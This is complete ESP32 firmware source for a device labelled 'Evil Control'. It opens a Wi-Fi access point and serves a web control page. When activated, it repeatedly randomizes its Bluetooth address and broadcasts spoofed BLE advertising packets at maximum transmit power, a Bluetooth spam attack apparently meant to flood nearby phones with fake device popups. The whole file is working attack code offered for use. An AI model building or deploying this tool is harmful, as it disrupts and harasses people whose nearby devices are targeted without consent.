#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "esp_random.h"
#include "esp_wifi.h"
#include "esp_mac.h"
#include "esp_http_server.h"
#include "led_strip.h"

// 必须包含 esp_bt.h 以操作 Controller
#include "esp_bt.h"

// --- 兼容性宏定义 ---
#ifndef ESP_BLE_PWR_TYPE_ADV
#define ESP_BLE_PWR_TYPE_ADV 0 
#endif
#ifndef ESP_PWR_LVL_P9
#define ESP_PWR_LVL_P9 7
#endif
// -------------------

// NimBLE Stack
#include "host/ble_hs.h"
#include "host/util/util.h"
#include "services/gap/ble_svc_gap.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"

#include "devices.h"

static const char *TAG = "EVIL_CONTROL";

// ================= 配置区域 =================
#define WIFI_SSID      "Evil-Control"
#define WIFI_PASS      "" // 空密码开放网络
#define MAX_STA_CONN   4
#define LED_GPIO       48 // S3 DevKitC-1 默认引脚
#define ATTACK_DELAY   150 
// ===========================================

// 全局状态
static volatile bool is_attacking = false;
static volatile bool is_led_enabled = true; // 新增：LED 总开关
static led_strip_handle_t led_strip;

// --- LED 核心控制 ---
// 统一管理：根据当前攻击状态和LED开关状态来刷新颜色
void refresh_led_state(void) {
    if (!led_strip) return;

    if (!is_led_enabled) {
        // 如果LED总开关关闭，强制灭灯 (R=0,G=0,B=0)
        led_strip_set_pixel(led_strip, 0, 0, 0, 0);
    } else {
        // 如果LED开启，根据攻击状态显示颜色
        if (is_attacking) {
            led_strip_set_pixel(led_strip, 0, 0, 25, 0); // 攻击中：绿色
        } else {
            led_strip_set_pixel(led_strip, 0, 15, 0, 15); // 待机中：紫色
        }
    }
    led_strip_refresh(led_strip);
}

void configure_led(void) {
    led_strip_config_t strip_config = {
        .strip_gpio_num = LED_GPIO,
        .max_leds = 1, 
    };
    led_strip_rmt_config_t rmt_config = {
        .resolution_hz = 10 * 1000 * 1000, 
        .flags.with_dma = false,
    };
    ESP_ERROR_CHECK(led_strip_new_rmt_device(&strip_config, &rmt_config, &led_strip));
    led_strip_clear(led_strip);
}

// --- BLE 核心逻辑 ---
void set_random_mac(void) {
    uint8_t addr[6];
    esp_fill_random(addr, 6);
    addr[5] |= 0xC0; 
    ble_hs_id_set_rnd(addr);
}

void perform_advertising_cycle(void) {
    struct ble_gap_adv_params adv_params;
    int device_type = esp_random() % 2;
    const uint8_t *payload_data;
    size_t payload_len;

    if (device_type == 0) {
        payload_data = DEVICES[esp_random() % DEVICES_COUNT];
        payload_len = 31;
    } else {
        payload_data = SHORT_DEVICES[esp_random() % SHORT_DEVICES_COUNT];
        payload_len = 23;
    }

    set_random_mac();
    ble_gap_adv_set_data(payload_data, payload_len);

    memset(&adv_params, 0, sizeof(adv_params));
    adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
    adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    adv_params.itvl_min = 32; 
    adv_params.itvl_max = 32;

    ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &adv_params, NULL, NULL);
}

// --- HTTP 服务器 ---

const char *HTML_PAGE = 
"<!DOCTYPE html>"
"<html lang='en'>"
"<head>"
"<meta charset='UTF-8'>"
"<meta name='viewport' content='width=device-width, initial-scale=1.0, user-scalable=no'>"
"<title>Evil Controller</title>"
"<style>"
    "body { background-color: #121212; color: #ffffff; font-family: sans-serif; margin: 0; display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; }"
    ".container { text-align: center; width: 90%; max-width: 400px; }"
    "h1 { font-weight: 300; letter-spacing: 2px; margin-bottom: 10px; color: #ccc; }"
    "#status-text { font-size: 14px; color: #666; margin-bottom: 30px; font-weight: bold; text-transform: uppercase; letter-spacing: 1px; }"
    ".btn { display: block; width: 100%; padding: 25px; margin: 15px 0; border: none; border-radius: 16px; font-size: 20px; font-weight: 600; cursor: pointer; transition: all 0.2s ease; box-shadow: 0 4px 15px rgba(0,0,0,0.3); -webkit-tap-highlight-color: transparent; }"
    ".btn:active { transform: scale(0.96); }"
    ".btn-on { background: linear-gradient(135deg, #00b09b, #96c93d); color: white; }"
    ".btn-off { background: linear-gradient(135deg, #8e44ad, #c0392b); color: white; }"
    ".btn-led { background: linear-gradient(135deg, #f39c12, #d35400); color: white; }"
    ".indicator { height: 10px; width: 10px; background-color: #444; border-radius: 50%; display: inline-block; margin-right: 8px; }"
    ".active .indicator { background-color: #00ff00; box-shadow: 0 0 10px #00ff00; }"
"</style>"
"</head>"
"<body>"
    "<div class='container'>"
        "<h1>EVIL CONTROL</h1>"
        "<div id='status-badge'><span class='indicator'></span><span id='status-text'>CONNECTING...</span></div>"
        "<button class='btn btn-on' onclick=\"sendCommand('on')\">ACTIVATE</button>"
        "<button class='btn btn-off' onclick=\"sendCommand('off')\">STANDBY</button>"
        "<button id='btn-led' class='btn btn-led' onclick=\"toggleLed()\">LIGHT: ON</button>"
    "</div>"
    "<script>"
        "function updateUI(is_active) {"
            "const text = document.getElementById('status-text');"
            "const badge = document.getElementById('status-badge');"
            "if(is_active) {"
                "text.innerText = 'SYSTEM ACTIVE';"
                "text.style.color = '#00ff00';"
                "badge.classList.add('active');"
            "} else {"
                "text.innerText = 'SYSTEM STANDBY';"
                "text.style.color = '#9b59b6';"
                "badge.classList.remove('active');"
            "}"
        "}"
        "function updateLedBtn(is_on) {"
            "const btn = document.getElementById('btn-led');"
            "if(is_on) { btn.innerText = 'LIGHT: ON'; btn.style.opacity = '1'; }"
            "else { btn.innerText = 'LIGHT: OFF'; btn.style.opacity = '0.5'; }"
        "}"
        "function sendCommand(cmd) {"
            "fetch('/' + cmd).then(res => {"
                "if(res.ok) updateUI(cmd === 'on');"
            "}).catch(e => alert('Connection Lost'));"
        "}"
        "function toggleLed() {"
            "fetch('/toggle_led').then(res => res.text()).then(state => {"
                "updateLedBtn(state === '1');"
            "});"
        "}"
        "window.onload = function() {"
            "fetch('/status').then(res => res.json()).then(data => {"
                "updateUI(data.active === 1);"
                "updateLedBtn(data.led === 1);"
            "});"
        "};"
    "</script>"
"</body>"
"</html>";

esp_err_t root_handler(httpd_req_t *req) {
    httpd_resp_send(req, HTML_PAGE, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// 状态查询接口 (返回 JSON)
esp_err_t status_handler(httpd_req_t *req) {
    char resp[64];
    // 格式: {"active": 1, "led": 1}
    sprintf(resp, "{\"active\": %d, \"led\": %d}", is_attacking ? 1 : 0, is_led_enabled ? 1 : 0);
    httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

// LED 切换接口
esp_err_t led_toggle_handler(httpd_req_t *req) {
    is_led_enabled = !is_led_enabled; // 切换状态
    refresh_led_state(); // 立即刷新物理灯光
    const char *resp = is_led_enabled ? "1" : "0";
    httpd_resp_send(req, resp, HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

esp_err_t on_handler(httpd_req_t *req) {
    is_attacking = true;
    refresh_led_state();
    ESP_LOGW(TAG, "CMD: ACTIVATE");
    httpd_resp_send(req, "OK", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

esp_err_t off_handler(httpd_req_t *req) {
    is_attacking = false;
    refresh_led_state();
    ESP_LOGW(TAG, "CMD: STANDBY");
    httpd_resp_send(req, "OK", HTTPD_RESP_USE_STRLEN);
    return ESP_OK;
}

void start_webserver(void) {
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.lru_purge_enable = true; 
    httpd_handle_t server = NULL;

    if (httpd_start(&server, &config) == ESP_OK) {
        httpd_uri_t uri_root = { .uri = "/", .method = HTTP_GET, .handler = root_handler, .user_ctx = NULL };
        httpd_uri_t uri_status = { .uri = "/status", .method = HTTP_GET, .handler = status_handler, .user_ctx = NULL };
        httpd_uri_t uri_led = { .uri = "/toggle_led", .method = HTTP_GET, .handler = led_toggle_handler, .user_ctx = NULL };
        httpd_uri_t uri_on = { .uri = "/on", .method = HTTP_GET, .handler = on_handler, .user_ctx = NULL };
        httpd_uri_t uri_off = { .uri = "/off", .method = HTTP_GET, .handler = off_handler, .user_ctx = NULL };
        
        httpd_register_uri_handler(server, &uri_root);
        httpd_register_uri_handler(server, &uri_status);
        httpd_register_uri_handler(server, &uri_led);
        httpd_register_uri_handler(server, &uri_on);
        httpd_register_uri_handler(server, &uri_off);
        ESP_LOGI(TAG, "UI Server running on port 80");
    }
}

// --- Wi-Fi 初始化 ---
void wifi_init_softap(void) {
    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_ap();
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);

    wifi_config_t wifi_config = {
        .ap = {
            .ssid = WIFI_SSID,
            .ssid_len = strlen(WIFI_SSID),
            .channel = 6, 
            .password = WIFI_PASS,
            .max_connection = MAX_STA_CONN,
            .authmode = WIFI_AUTH_OPEN,
        },
    };
    if (strlen(WIFI_PASS) > 0) wifi_config.ap.authmode = WIFI_AUTH_WPA_WPA2_PSK;

    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_set_config(WIFI_IF_AP, &wifi_config);
    esp_wifi_start();
    ESP_LOGI(TAG, "AP Started: %s", WIFI_SSID);
}

// --- 核心任务 ---
void juice_task(void *param) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    while (1) {
        if (is_attacking) {
            ble_gap_adv_stop();
            perform_advertising_cycle();
            vTaskDelay(pdMS_TO_TICKS(ATTACK_DELAY));
        } else {
            if (ble_gap_adv_stop() == 0) {
            }
            vTaskDelay(pdMS_TO_TICKS(500));
        }
    }
}

// NimBLE 任务
void ble_host_task(void *param) {
    nimble_port_run();
    nimble_port_freertos_deinit();
}
void on_sync(void) {}

void app_main(void) {
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        nvs_flash_init();
    }

    // 1. 初始化
    configure_led();
    // 默认开启，刷新状态 (此时攻击为false，所以是紫色)
    refresh_led_state(); 

    // 2. 网络
    wifi_init_softap();
    start_webserver();

    // 3. 蓝牙
    nimble_port_init();
    ble_hs_cfg.sync_cb = on_sync;
    nimble_port_freertos_init(ble_host_task);
    
    // 4. 任务
    xTaskCreate(juice_task, "juice", 4096, NULL, 5, NULL);
}